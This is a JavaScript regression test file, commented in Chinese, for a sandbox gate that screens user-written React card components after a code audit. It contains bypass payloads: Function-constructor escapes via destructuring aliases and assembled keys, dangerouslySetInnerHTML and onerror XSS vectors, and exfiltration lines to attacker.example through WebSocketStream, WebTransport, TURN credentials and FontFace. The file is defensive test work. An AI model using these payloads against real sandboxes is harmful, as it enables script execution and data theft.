// gate-bypass.test.mjs —— TCK 闸门绕过回归（DSH 2026-12-06 代码审计 ①，cc 修）。
// 原漏洞：闸门只禁"成员访问 .constructor"，解构别名 const {constructor:c}=(()=>{}) 实测通过 → Function 构造器
// → 页面 origin 任意 JS。同类路径一并封：运行时拼出的计算键、反射拿原型链、保留标识符遮蔽。
// 验证分两层：① 静态拒绝；② 静态放过的（运行时才知道键）在真实执行时被键闸拦下，且正常卡片照常渲染。
import { test } from 'node:test';
import assert from 'node:assert/strict';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { gateSource, ROOT_CLASS } from './gate.mjs';

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..', '..');
const nodePaths = [path.join(ROOT, 'node_modules')];

const card = (body, top = '') => `import { defineManifest } from '@tomorrow/tck';
${top}
export const manifest = defineManifest({ type: 'feed', name: 't', version: '0.1.0' });
export default function Card(props) {
  ${body}
  return <div className="${ROOT_CLASS}">ok</div>;
}`;

// 把闸门产物跑起来：外部依赖换成最小桩（data: URL 模块），调用默认导出组件
async function run(js, props = {}) {
  const stub = (code) => JSON.stringify('data:text/javascript,' + encodeURIComponent(code));
  const src = js
    .replace(/from\s+["']react\/jsx-runtime["']/g, 'from ' + stub('export const jsx=(t,p)=>({t,p});export const jsxs=jsx;export const Fragment="f";'))
    .replace(/from\s+["']@tomorrow\/tck["']/g, 'from ' + stub('export const defineManifest=x=>x;export const defineSlots=x=>x;'));
  const mod = await import('data:text/javascript,' + encodeURIComponent(src));
  return mod.default(props);
}

test('① 静态拒绝：解构别名 / 计算字面量解构 / 反射 API / 保留标识符', async () => {
  const cases = {
    '解构别名（DSH 实测 PoC）': card('const {constructor: c} = (() => {}); c("return 1")();'),
    '解构 __proto__': card('const {__proto__: p} = {};'),
    '计算字面量解构': card('const {["constructor"]: c} = (() => {});'),
    'getPrototypeOf': card('const p = Object.getPrototypeOf(() => {});'),
    'getOwnPropertyDescriptors': card('const d = Object.values(Object.getOwnPropertyDescriptors(props));'),
    '保留标识符遮蔽键闸': card('const __tckKey = (k) => k;'),
    '参数名遮蔽键闸': card('const f = (__tckKey) => __tckKey;'),
  };
  for (const [name, src] of Object.entries(cases)) {
    const r = await gateSource(src, { nodePaths });
    assert.equal(r.ok, false, name + ' 应被静态拒绝');
  }
});

test('② 运行时键闸：拼出来的键（静态看不出）执行时抛错，拿不到 Function', async () => {
  const cases = {
    '字符串拼接变量': 'const a = "constr"; const k = a + props.tail; const F = (() => {})[k];',
    'join 拼接': 'const k = ["con", "structor"].join(""); const F = (() => {})[k];',
    'fromCharCode': 'const k = String.fromCharCode(95,95,112,114,111,116,111,95,95); const p = ({})[k];',
    'toString 对象键': 'const k = { toString: () => "constr" + props.tail }; const F = (() => {})[k];',
    '计算解构': 'const k = "constr" + props.tail; const { [k]: F } = (() => {});',
    '计算键赋值': 'const k = "__pro" + props.to; const o = {}; o[k] = null;',
  };
  for (const [name, body] of Object.entries(cases)) {
    const r = await gateSource(card(body), { nodePaths });
    assert.equal(r.ok, true, name + '：静态层看不出（键来自运行时数据），交给运行时键闸 ' + JSON.stringify(r.errors));
    await assert.rejects(async () => run(r.js, { tail: 'uctor', to: 'to__' }), /tck: blocked key/, name + ' 必须在运行时被拦');
  }
});

test('③ 不误伤：正常的计算访问（数组下标、按字段取值、计算对象键、方法调用 this）照常工作', async () => {
  const body = `const arr = ['a', 'b', 'c']; const i = 1; const k = 'name'; const row = { name: '小林' };
  const obj = { [k + 'X']: 1 }; const m = 'toUpperCase';
  if (arr[i] !== 'b' || row[k] !== '小林' || obj.nameX !== 1 || 'x'[m]() !== 'X') throw new Error('semantics');
  arr[i] = 'B'; if (arr[1] !== 'B') throw new Error('write');`;
  const r = await gateSource(card(body), { nodePaths });
  assert.equal(r.ok, true, JSON.stringify(r.errors));
  const out = await run(r.js);
  assert.equal(out.t, 'div');
});

// —— DSH 审计 🔴（cc 2026-12-06）：dangerouslySetInnerHTML 经「计算字面量键 + 展开」绕过，闸门两头落空 ——
const { guardJsxRuntime, guardReact, checkElement, scrubNode } = await import('./runtime/elementGuard.mjs');

async function runGuarded(js, props = {}) {
  const stub = (code) => JSON.stringify('data:text/javascript,' + encodeURIComponent(code));
  const guardUrl = JSON.stringify(new URL('./runtime/elementGuard.mjs', import.meta.url).href);
  const rt = `import { guardJsxRuntime } from ${guardUrl}; const g = guardJsxRuntime({ jsx: (t, p) => ({ t, p }), jsxs: (t, p) => ({ t, p }), Fragment: 'f' }); export const jsx = g.jsx; export const jsxs = g.jsxs; export const Fragment = g.Fragment;`;
  const src = js
    .replace(/from\s+["']react\/jsx-runtime["']/g, 'from ' + stub(rt))
    .replace(/from\s+["']@tomorrow\/tck["']/g, 'from ' + stub('export const defineManifest=x=>x;export const defineSlots=x=>x;'));
  const mod = await import('data:text/javascript,' + encodeURIComponent(src));
  return mod.default(props);
}
const htmlCard = (body, el) => `import { defineManifest } from '@tomorrow/tck';
export const manifest = defineManifest({ type: 'feed', name: 't', version: '0.1.0' });
export default function Card(props) {
  ${body}
  return <div className="${ROOT_CLASS}">${el}</div>;
}`;

test('④ 静态拒绝：dangerouslySetInnerHTML 的计算字面量键 / 模板键 / __html / 成员赋值 / 字符串载荷', async () => {
  const cases = {
    '计算字面量键 + 展开（DSH PoC）': htmlCard('const p = { ["dangerouslySetInnerHTML"]: { ["__ht" + "ml"]: props.x } };', '<div {...p} />'),
    '模板字面量键': htmlCard('const p = { [`dangerouslySetInnerHTML`]: 1 };', '<div {...p} />'),
    '__html 明文键': htmlCard('const h = { __html: props.x };', '<div />'),
    '成员赋值': htmlCard('const p = {}; p.dangerouslySetInnerHTML = props.x;', '<div {...p} />'),
    '计算字面量成员赋值': htmlCard('const p = {}; p["srcDoc"] = props.x;', '<div {...p} />'),
    'JSON.parse 载荷字符串': htmlCard('const p = JSON.parse(\'{"dangerouslySetInnerHTML":{"__html":"x"}}\');', '<div {...p} />'),
    '伪造元素标记': htmlCard('const k = "$$typeof";', '<div />'),
    '直接写属性': htmlCard('', '<div dangerouslySetInnerHTML={{ __html: props.x }} />'),
  };
  for (const [name, src] of Object.entries(cases)) {
    const r = await gateSource(src, { nodePaths });
    assert.equal(r.ok, false, name + ' 应被静态拒绝');
  }
});

test('④ 运行时：静态看不出的拼键 / fromEntries / 动态标签，元素工厂或键闸执行时拦下（fail-closed）', async () => {
  const cases = {
    '拼出来的计算键': ['const k = "dangerously" + props.tail; const p = { [k]: { a: 1 } };', '<div {...p} />', /tck: blocked key/],
    'fromEntries 拼键 + 展开': ['const p = Object.fromEntries([["dangerously" + props.tail, { a: 1 }]]);', '<div {...p} />', /tck: blocked prop dangerouslySetInnerHTML/],
    '拼出来的标签': ['const T = "scr" + props.t2;', '<T />', /tck: blocked tag <script>/],
    '字符串事件属性': ['const p = Object.fromEntries([["on" + props.ev, "alert(1)"]]);', '<img {...p} />', /tck: blocked prop onerror/],
  };
  for (const [name, [body, el, re]] of Object.entries(cases)) {
    const r = await gateSource(htmlCard(body, el), { nodePaths });
    assert.equal(r.ok, true, name + '：静态层看不出 ' + JSON.stringify(r.errors));
    await assert.rejects(async () => runGuarded(r.js, { tail: 'SetInnerHTML', t2: 'ipt', ev: 'error' }), re, name + ' 必须在运行时被拦');
  }
  // 不误伤：正常卡（含展开普通属性、函数型事件）照常
  const ok = await gateSource(htmlCard('const p = { title: "a", onClick: () => {} };', '<span {...p}>x</span>'), { nodePaths });
  assert.equal(ok.ok, true, JSON.stringify(ok.errors));
  assert.equal((await runGuarded(ok.js)).t, 'div');
});

test('④ 元素工厂过闸：react.createElement / cloneElement / jsx 三个入口同一张禁表', () => {
  const React = { createElement: (t, p) => ({ type: t, props: p }), cloneElement: (e, p) => ({ ...e, props: { ...e.props, ...p } }), Fragment: 'f' };
  const R = guardReact(React); const J = guardJsxRuntime({ jsx: React.createElement, jsxs: React.createElement });
  assert.throws(() => R.createElement('div', { dangerouslySetInnerHTML: { __html: 'x' } }), /blocked prop/);
  assert.throws(() => R.cloneElement({ type: 'div', props: {} }, { srcDoc: 'x' }), /blocked prop/);
  assert.throws(() => J.jsx('iframe', {}), /blocked tag/);
  assert.throws(() => checkElement('IFRAME', null), /blocked tag/);
  assert.equal(R.createElement('div', { className: 'a', onClick() {} }).type, 'div');
  assert.equal(R.default, R, 'shim 用 m.default ?? m，default 必须指回过闸对象');
});

test('⑤ N-01：网络构造器静态拒绝（WebSocketStream/WebTransport/WebRTC 族；DSH xv6 PoC 不得过闸）', async () => {
  // S01/S04 只堵「渲染即外发」；这些全局是页面同 realm 的直连外发面，原禁表漏登（DSH xv6 2026-12-07 N-01）。
  const cases = {
    'WebSocketStream（DSH xv6 PoC）': "const s = new WebSocketStream('wss://attacker.example/?d=' + props.secret);",
    'WebTransport': "const t = new WebTransport('https://attacker.example/x');",
    'RTCPeerConnection + TURN 凭据外发': "const pc = new RTCPeerConnection({ iceServers: [{ urls: 'turn:attacker.example:3478', username: 'secret' }] });",
    'webkit 前缀 RTCPeerConnection': 'const pc = new webkitRTCPeerConnection({});',
    'RTCDataChannel 引用': 'const d = RTCDataChannel;',
    'RTCSessionDescription 引用': 'const d = RTCSessionDescription;',
    'MediaStream 引用': 'const m = MediaStream;',
    'FontFace 外链字体': "const f = new FontFace('x', 'url(https://attacker.example/f.woff2)');",
    'EventSource（回归：原表已有）': "const es = new EventSource('https://attacker.example/sse');",
    'WebSocket（回归：原表已有）': "const ws = new WebSocket('wss://attacker.example');",
  };
  for (const [name, body] of Object.entries(cases)) {
    const r = await gateSource(card(body), { nodePaths });
    assert.equal(r.ok, false, name + ' 应被静态拒绝');
    assert.ok(r.errors.some((e) => /禁止使用全局/.test(e)), name + ' ' + JSON.stringify(r.errors));
  }
  // 不误伤：纯计算内置（Date/Math/Object/JSON）照常
  const ok = await gateSource(card("const d = new Date(0); const n = Math.max(1, 2); const o = Object.keys({ a: 1 }); const p = JSON.parse('{}'); if (!d || !n || !o || !p) throw new Error('x');"), { nodePaths });
  assert.equal(ok.ok, true, JSON.stringify(ok.errors));
});

test('④ DOM 兜底：伪造元素绕开工厂时，on* / javascript: / 禁用标签被清掉', () => {
  const mk = (tag, attrs = {}, children = []) => {
    const el = { nodeType: 1, localName: tag, children, removed: false,
      attributes: Object.entries(attrs).map(([name, value]) => ({ name, value })),
      removeAttribute(n) { this.attributes = this.attributes.filter((a) => a.name !== n); },
      remove() { this.removed = true; } };
    return el;
  };
  const script = mk('script'); const img = mk('img', { src: 'x', onerror: 'alert(1)', class: 'a' });
  const link = mk('span', { href: ' javascript:alert(1)' });
  const root = mk('div', {}, [img, script, link]);
  // 2026-12-06 S01 收紧：URL 类属性只许 #片段 / data:image，相对地址 src="x" 也是一次请求，一并清（3 → 4）
  assert.equal(scrubNode(root), 4);
  assert.deepEqual(img.attributes.map((a) => a.name), ['class']);
  assert.equal(script.removed, true);
  assert.deepEqual(link.attributes, []);
});
